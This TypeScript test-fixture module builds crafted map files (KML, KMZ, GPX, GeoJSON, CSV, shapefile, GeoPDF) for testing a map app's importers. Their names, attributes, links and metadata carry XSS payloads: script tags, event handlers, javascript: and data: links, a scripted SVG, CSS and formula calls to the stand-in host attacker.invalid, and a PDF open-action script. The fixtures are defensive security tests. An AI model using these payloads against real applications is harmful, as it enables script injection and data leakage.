/**
 * Crafted map files whose every name, description, attribute, colour, icon
 * and link tries to become part of the page: script tags, event-handler
 * attributes, `javascript:` and `data:` links, an SVG with a script, styles,
 * frames, a <base>, very long text, control characters and right-to-left
 * overrides. Read by test/hostile-files.test.ts (jsdom, through the real
 * import code) and by scripts/policy-run/run.ts (the built page in headless
 * Chrome).
 *
 * If anything of them ever runs, it sets `window[PWNED]` to where it came
 * from; anything that loads something asks `attacker.invalid`, a name that
 * never exists (RFC 6761). Every name and place is made up.
 *
 * Plain TypeScript that Node can run by stripping types (scripts/policy-run).
 */
import { strToU8, zipSync } from 'fflate'
import { PDFDocument, PDFName, PDFString } from 'pdf-lib'
import { buildGeoPdf, FIELD_MAP, LETTER_PORTRAIT } from './geopdf-builder.ts'
import { pointShapefile } from './layers.ts'

/** What a payload that runs sets on `window`. */
export const PWNED = '__carmanahPwned'
/** A host that never exists: a request to it means something from a file was fetched. */
export const ATTACKER = 'attacker.invalid'

/** Script that marks `where` as run. */
const run = (where: string) => `window.${PWNED}='${where}'`

/** Markup that becomes a script, a style, a frame or a fetch if it is ever put into the page as markup. */
export function hostileMarkup(where: string): string {
  return (
    `<script>${run(where)}</script>` +
    `<img src=x onerror="${run(where)}">` +
    `<svg onload="${run(where)}"><script>${run(where)}</script></svg>` +
    `<a href="javascript:${run(where)}" onclick="${run(where)}">tap</a>` +
    `<iframe srcdoc="&lt;script&gt;parent.${PWNED}='${where}'&lt;/script&gt;"></iframe>` +
    `<style>*{display:none!important}</style>` +
    `<div style="background:url(https://${ATTACKER}/${where}.png)">styled</div>` +
    `<object data="https://${ATTACKER}/${where}.swf"></object>` +
    `<base href="https://${ATTACKER}/">` +
    `<meta http-equiv="refresh" content="0;url=https://${ATTACKER}/">` +
    `<details open ontoggle="${run(where)}">`
  )
}

/** A `javascript:` address. */
export const jsLink = (where: string) => `javascript:${run(where)}`
/** A `data:` address holding a page with a script. */
export const dataLink = (where: string) => `data:text/html,<script>${run(where)}</script>`
/** Right-to-left override, isolates and invisible characters (all allowed in XML). */
export const BIDI = '\u202Egnp.exe\u202C \u2066isolated\u2069 \u200Bzero\u200Fwidth\u061C'
/** Control characters (not allowed in XML: only in GeoJSON, CSV and shapefiles). */
export const CONTROL = '\u0001\u0007\u0008\u001b[31mred\u007f\u0085'
/** Very long text. */
export const LONG = 'Long name '.repeat(5_000)

/** Every crafted file has its main name start with this, so a test can find it on screen. */
export const NAME = 'Crafted'

const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;')
const cdata = (s: string) => `<![CDATA[${s.replace(/]]>/g, ']]]]><![CDATA[>')}]]>`

/** A 1×1 PNG. */
export const PNG_1PX = Uint8Array.from(
  atob('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='),
  (c) => c.charCodeAt(0),
)

/** An SVG that runs script and fetches if it is ever put into the page instead of shown as an image. */
export const EVIL_SVG =
  `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="32" height="32" onload="${run('kmz-svg-onload')}">` +
  `<script>${run('kmz-svg-script')}</script>` +
  `<image href="https://${ATTACKER}/svg-image.png" width="32" height="32"/>` +
  `<foreignObject width="32" height="32"><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:${run('kmz-svg-iframe')}"></iframe></foreignObject>` +
  `<circle cx="16" cy="16" r="12" fill="red"/></svg>`

// Victoria, BC: where the map opens.
const LON = -123.372
const LAT = 48.4235

export function hostileKml(where = 'kml'): string {
  const h = (part: string) => hostileMarkup(`${where}-${part}`)
  return `<?xml version="1.0" encoding="UTF-8"?>
<kml xmlns="http://www.opengis.net/kml/2.2">
<Document>
  <name>${esc(`${NAME} ${where} document ${h('doc-name')}`)}</name>
  <description>${cdata(h('doc-description'))}</description>
  <Style id="svg-icon">
    <IconStyle><color>${esc(`red;background:url(https://${ATTACKER}/icon-color.png)`)}</color><Icon><href>files/evil.svg</href></Icon></IconStyle>
    <LineStyle><color>${esc(`url(https://${ATTACKER}/line-color.png)`)}</color><width>1e309</width></LineStyle>
    <PolyStyle><color>expression(alert(1))</color></PolyStyle>
  </Style>
  <Style id="remote-icon"><IconStyle><Icon><href>https://${ATTACKER}/icon.png</href></Icon></IconStyle></Style>
  <Style id="js-icon"><IconStyle><Icon><href>${esc(jsLink(`${where}-icon-href`))}</href></Icon></IconStyle></Style>
  <Style id="data-icon"><IconStyle><Icon><href>${esc(`data:image/svg+xml,${EVIL_SVG}`)}</href></Icon></IconStyle></Style>
  <Folder>
    <name>${esc(`${NAME} ${where} folder ${h('folder-name')}`)}</name>
    <Placemark>
      <name>${esc(`${NAME} ${where} pin ${h('name')} ${BIDI}`)}</name>
      <description>${cdata(`${h('description')}<img src="files/photo.png"><img src="https://${ATTACKER}/photo.png"><a href="${jsLink(`${where}-description-link`)}">open</a>`)}</description>
      <styleUrl>#svg-icon</styleUrl>
      <ExtendedData>
        <Data name="${esc(`<b onmouseover="${run(`${where}-data-name`)}">key</b>`)}"><value>${esc(h('data-value'))}</value></Data>
        <Data name="Website"><value>${esc(jsLink(`${where}-website`))}</value></Data>
        <Data name="Picture"><value>${esc(dataLink(`${where}-picture`))}</value></Data>
        <Data name="__proto__"><value>${esc(h('proto'))}</value></Data>
        <Data name="pdfmaps_photos"><value>files/photo.png</value></Data>
      </ExtendedData>
      <Point><coordinates>${LON},${LAT}</coordinates></Point>
    </Placemark>
    <Placemark><name>${esc(`${where} remote icon`)}</name><styleUrl>#remote-icon</styleUrl><Point><coordinates>${LON + 0.002},${LAT}</coordinates></Point></Placemark>
    <Placemark><name>${esc(`${where} script icon`)}</name><styleUrl>#js-icon</styleUrl><Point><coordinates>${LON + 0.004},${LAT}</coordinates></Point></Placemark>
    <Placemark><name>${esc(`${where} data icon`)}</name><styleUrl>#data-icon</styleUrl><Point><coordinates>${LON + 0.006},${LAT}</coordinates></Point></Placemark>
    <Placemark>
      <name>${esc(LONG)}</name>
      <description>${esc(LONG)}</description>
      <LineString><coordinates>${LON},${LAT} ${LON + 0.01},${LAT + 0.005}</coordinates></LineString>
    </Placemark>
    <Placemark>
      <name>${esc(BIDI)}</name>
      <Polygon><outerBoundaryIs><LinearRing><coordinates>${LON},${LAT} ${LON + 0.005},${LAT} ${LON + 0.005},${LAT + 0.005} ${LON},${LAT}</coordinates></LinearRing></outerBoundaryIs></Polygon>
    </Placemark>
  </Folder>
  <x:base xmlns:x="http://www.w3.org/1999/xhtml" href="https://${ATTACKER}/xhtml-base/"/>
  <x:img xmlns:x="http://www.w3.org/1999/xhtml" src="https://${ATTACKER}/xhtml-img.png" onerror="${run(`${where}-xhtml-img`)}"/>
  <x:script xmlns:x="http://www.w3.org/1999/xhtml">${run(`${where}-xhtml-script`)}</x:script>
  <NetworkLink><name>remote</name><Link><href>https://${ATTACKER}/network-link.kml</href></Link></NetworkLink>
  <GroundOverlay><name>overlay</name><Icon><href>https://${ATTACKER}/overlay.png</href></Icon><LatLonBox><north>${LAT + 0.01}</north><south>${LAT}</south><east>${LON + 0.01}</east><west>${LON}</west></LatLonBox></GroundOverlay>
</Document>
</kml>
`
}

export function hostileKmz(where = 'kmz'): Uint8Array {
  return zipSync({
    'doc.kml': strToU8(hostileKml(where)),
    'files/evil.svg': strToU8(EVIL_SVG),
    'files/photo.png': PNG_1PX,
    // A picture whose name says SVG and whose bytes are a page: still never markup.
    'files/page.svg': strToU8(`<html><body onload="${run(`${where}-page`)}"><script>${run(`${where}-page`)}</script></body></html>`),
  })
}

export function hostileGpx(where = 'gpx'): string {
  const h = (part: string) => esc(hostileMarkup(`${where}-${part}`))
  return `<?xml version="1.0" encoding="UTF-8"?>
<gpx version="1.1" creator="${h('creator')}" xmlns="http://www.topografix.com/GPX/1/1">
  <metadata><name>${esc(`${NAME} ${where} `)}${h('metadata-name')}</name><desc>${h('metadata-desc')}</desc><link href="${esc(jsLink(`${where}-metadata-link`))}"><text>${h('link-text')}</text></link></metadata>
  <wpt lat="${LAT}" lon="${LON}">
    <time>+275760-09-13T00:00:00.001Z</time>
    <name>${esc(`${NAME} ${where} waypoint `)}${h('name')} ${esc(BIDI)}</name>
    <cmt>${h('cmt')}</cmt>
    <desc>${h('desc')}</desc>
    <link href="${esc(jsLink(`${where}-link`))}"><text>link</text></link>
    <link href="${esc(dataLink(`${where}-data-link`))}"/>
    <sym>${h('sym')}</sym>
  </wpt>
  <trk><name>${esc(LONG)}</name><desc>${h('track-desc')}</desc><trkseg>
    <trkpt lat="${LAT}" lon="${LON}"><time>2026-12-29T10:00:00Z</time></trkpt>
    <trkpt lat="${LAT + 0.003}" lon="${LON + 0.004}"><time>2026-12-29T10:05:00Z</time></trkpt>
  </trkseg></trk>
</gpx>
`
}

export function hostileGeoJson(where = 'geojson'): string {
  const h = (part: string) => hostileMarkup(`${where}-${part}`)
  return JSON.stringify({
    type: 'FeatureCollection',
    name: `${NAME} ${where} ${h('collection-name')}`,
    features: [
      {
        type: 'Feature',
        geometry: { type: 'Point', coordinates: [LON, LAT] },
        properties: {
          name: `${NAME} ${where} point ${h('name')} ${CONTROL} ${BIDI}`,
          description: h('description'),
          'marker-color': `url(https://${ATTACKER}/marker-color.png)`,
          'marker-symbol': h('symbol'),
          stroke: `red;background:url(https://${ATTACKER}/stroke.png)`,
          fill: 'expression(alert(1))',
          [`<img src=x onerror="${run(`${where}-key`)}">`]: h('value'),
          Website: jsLink(`${where}-website`),
          Picture: dataLink(`${where}-picture`),
          nested: { inner: h('nested') },
          time: 1e20,
          links: [{ href: jsLink(`${where}-links`) }],
        },
      },
      {
        type: 'Feature',
        geometry: { type: 'LineString', coordinates: [[LON, LAT], [LON + 0.01, LAT + 0.004]] },
        properties: { name: LONG, coordinateProperties: { times: [1e20, -1e20] }, 'stroke-width': 1e308 },
      },
    ],
  })
}

/** A CSV with markup and spreadsheet formulas in its names, notes, headers and cells. */
export function hostileCsv(where = 'csv'): string {
  const q = (s: string) => `"${s.replace(/"/g, '""')}"`
  const h = (part: string) => hostileMarkup(`${where}-${part}`)
  return [
    ['name', 'latitude', 'longitude', 'notes', `<img src=x onerror="${run(`${where}-header`)}">`, 'color', 'symbol'].map(q).join(','),
    [`${NAME} ${where} row ${h('name')} ${CONTROL}`, String(LAT), String(LON), h('notes'), `=HYPERLINK("https://${ATTACKER}/","x")`, `url(https://${ATTACKER}/c.png)`, h('symbol')].map(q).join(','),
    [BIDI, String(LAT + 0.002), String(LON + 0.002), jsLink(`${where}-notes-link`), '@SUM(1+1)', 'red', ''].map(q).join(','),
  ].join('\r\n')
}

/** A zipped point shapefile with markup in its field names and values. */
export function hostileShapefile(where = 'shapefile'): Uint8Array {
  const h = (part: string) => hostileMarkup(`${where}-${part}`)
  const fields = [
    { name: 'NAME', type: 'C' as const, len: 254 },
    { name: '<i>x</i>', type: 'C' as const, len: 254 },
    { name: 'NOTES', type: 'C' as const, len: 254 },
  ]
  const { shp, shx, dbf, prj } = pointShapefile(
    [
      { x: LON, y: LAT, attrs: [`${NAME} ${where} ${h('name')}`.slice(0, 254), h('field').slice(0, 254), `${CONTROL}${BIDI}${h('notes')}`.slice(0, 254)] },
      { x: LON + 0.003, y: LAT + 0.001, attrs: [jsLink(`${where}-value`), dataLink(`${where}-data`), 'x'.repeat(254)] },
    ],
    fields,
  )
  const base = `crafted<b onmouseover="${run(`${where}-entry`)}">`
  return zipSync({ [`${base}.shp`]: shp, [`${base}.shx`]: shx, [`${base}.dbf`]: dbf, [`${base}.prj`]: prj, [`${base}.cpg`]: strToU8('UTF-8') })
}

/**
 * A GeoPDF with markup in its title, subject, keywords and author, a script
 * set to run when it opens, and links to `javascript:` and to the attacker:
 * the importer reads none of them, and pdf.js runs none.
 */
export async function hostileGeoPdf(where = 'geopdf'): Promise<Uint8Array> {
  const { bytes } = await buildGeoPdf([{ size: LETTER_PORTRAIT, frames: [FIELD_MAP] }])
  const doc = await PDFDocument.load(bytes, { updateMetadata: false })
  const h = (part: string) => hostileMarkup(`${where}-${part}`)
  doc.setTitle(`${NAME} ${where} ${h('title')}`)
  doc.setSubject(h('subject'))
  doc.setAuthor(h('author'))
  doc.setKeywords([h('keywords'), BIDI])
  const ctx = doc.context
  doc.catalog.set(PDFName.of('OpenAction'), ctx.obj({ S: 'JavaScript', JS: PDFString.of(`app.alert(1);${run(`${where}-open-action`)}`) }))
  const page = doc.getPage(0)
  const link = (uri: string, y: number) =>
    ctx.register(ctx.obj({ Type: 'Annot', Subtype: 'Link', Rect: [20, y, 200, y + 20], Border: [0, 0, 0], A: { S: 'URI', URI: PDFString.of(uri) } }))
  page.node.set(PDFName.of('Annots'), ctx.obj([link(jsLink(`${where}-annotation`), 20), link(`https://${ATTACKER}/pdf-link`, 50)]))
  return doc.save({ useObjectStreams: false })
}

/** A file name that is markup. */
export const hostileFileName = (where: string, extension: string) => `${NAME} <img src=x onerror="${run(`${where}-file-name`)}">${BIDI}.${extension}`

export interface CraftedFile {
  /** Which importer reads it. */
  kind: 'kml' | 'kmz' | 'gpx' | 'geojson' | 'csv' | 'shapefile' | 'geopdf'
  name: string
  bytes: Uint8Array
}

/** One crafted file for each importer. */
export async function craftedFiles(): Promise<CraftedFile[]> {
  return [
    { kind: 'kml', name: hostileFileName('kml', 'kml'), bytes: strToU8(hostileKml('kml')) },
    { kind: 'kmz', name: hostileFileName('kmz', 'kmz'), bytes: hostileKmz('kmz') },
    { kind: 'gpx', name: hostileFileName('gpx', 'gpx'), bytes: strToU8(hostileGpx('gpx')) },
    { kind: 'geojson', name: hostileFileName('geojson', 'geojson'), bytes: strToU8(hostileGeoJson('geojson')) },
    { kind: 'csv', name: hostileFileName('csv', 'csv'), bytes: strToU8(hostileCsv('csv')) },
    { kind: 'shapefile', name: hostileFileName('shapefile', 'zip'), bytes: hostileShapefile('shapefile') },
    { kind: 'geopdf', name: hostileFileName('geopdf', 'pdf'), bytes: await hostileGeoPdf('geopdf') },
  ]
}
